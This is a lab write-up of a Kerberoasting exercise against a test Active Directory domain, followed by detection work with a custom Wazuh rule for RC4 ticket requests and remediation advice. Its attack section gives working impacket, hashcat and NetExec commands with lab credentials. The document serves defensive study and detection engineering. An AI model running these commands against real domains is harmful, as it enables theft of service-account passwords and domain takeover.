# Exercise 01 · Kerberoasting (T1558.003)

**Result:** an ordinary domain user (`jsmith`) obtained a Domain Admin password offline in seconds, without touching the domain controller's disk. Out of the box, the SIEM raised no alert for the successful attack.

| | |
|---|---|
| Starting access | Domain user `jsmith` (initial foothold) |
| Target | `svc_sql`: user account with an SPN, weak password, Domain Admins member |
| Attacker | Kali 10.10.20.118 (ATTACK VLAN) |
| Outcome | `svc_sql:Password1` → `(Pwn3d!)` on DC01 |

## Background

Any authenticated user can request a Kerberos service ticket (TGS) for any account that has a Service Principal Name. Part of the ticket is encrypted with the service account's password hash. If the requester asks for **RC4** (etype 23), that blob can be brute-forced offline. The DC sees only a normal ticket request.

## Attack

```bash
# 1. Request TGS tickets for every user-account SPN
impacket-GetUserSPNs corp.internal/jsmith:'Summer2026!' -dc-ip 10.10.10.10 -request -outputfile kerberoast.txt
# → svc_sql  MSSQLSvc/sql01.corp.internal:1433  memberOf Domain Admins
# → $krb5tgs$23$*svc_sql$CORP.INTERNAL$...   (23 = RC4)

# 2. Crack offline
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt --force
hashcat -m 13100 kerberoast.txt --show      # ...:Password1

# 3. Prove impact
nxc smb 10.10.10.10 -u svc_sql -p 'Password1' -d corp.internal
# [+] corp.internal\svc_sql:Password1 (Pwn3d!)
```

![Cracked hash and Pwn3d](../evidence/01-kerberoast-pwn3d.png)

## Detection

### What the logs contained

DC01 logged event **4769** (*A Kerberos service ticket was requested*) with:

| Field | Value | Why it matters |
|---|---|---|
| `serviceName` | `svc_sql` | A user account, not a computer (`$`) |
| `ticketEncryptionType` | `0x17` | RC4. Modern clients use AES (`0x12`) |
| `targetUserName` | `jsmith@CORP.INTERNAL` | Who asked |
| `ipAddress` | `::ffff:10.10.20.118` | From the attacker VLAN |

### Gap found

Wazuh stores alerts, not raw events. No default rule matches a successful 4769, so the attack left **nothing searchable** in the dashboard. A mistyped password attempt during the same session (4625) *did* alert by default. The noisy failure was visible; the successful attack was not.

### Rule written

[`configs/wazuh/local_rules.xml`](../configs/wazuh/local_rules.xml), rule **100100**, level 12:

- 4769
- AND encryption type `0x17`
- AND service name not ending in `$`

It is tagged T1558.003, so it appears on the MITRE ATT&CK dashboard under Credential Access.

Validation: re-run `GetUserSPNs`, then search `rule.id:100100`.

<!-- Add after the rule fires: ![Wazuh alert 100100](../evidence/01-kerberoast-wazuh-alert.png) -->

### Tuning notes

- Legacy apps or old trusts may still request RC4 legitimately. Baseline first, then exclude by `serviceName` rather than lowering the level.
- Stronger correlation: one account requesting tickets for many SPNs within a short window (a frequency rule on top of 100100).

## Remediation

| Fix | Effect |
|---|---|
| Long random password (25+ chars) or a **gMSA** for service accounts | Offline cracking becomes infeasible |
| Remove `svc_sql` from Domain Admins (least privilege) | A cracked service account no longer equals domain compromise |
| Set `msDS-SupportedEncryptionTypes` to AES-only on service accounts; phase out RC4 domain-wide | Removes the fast-to-crack ticket type |
| Keep rule 100100 for anything that still requests RC4 | Detection for what remains |

Re-test after hardening. `GetUserSPNs` should return an AES (`$krb5tgs$18$`) ticket or none, and hashcat should fail against rockyou.

## Other findings from this session

- **Null sessions allowed** on DC01 (`Null Auth:True` in NetExec output). Anonymous SMB enumeration is possible. Queued for hardening.
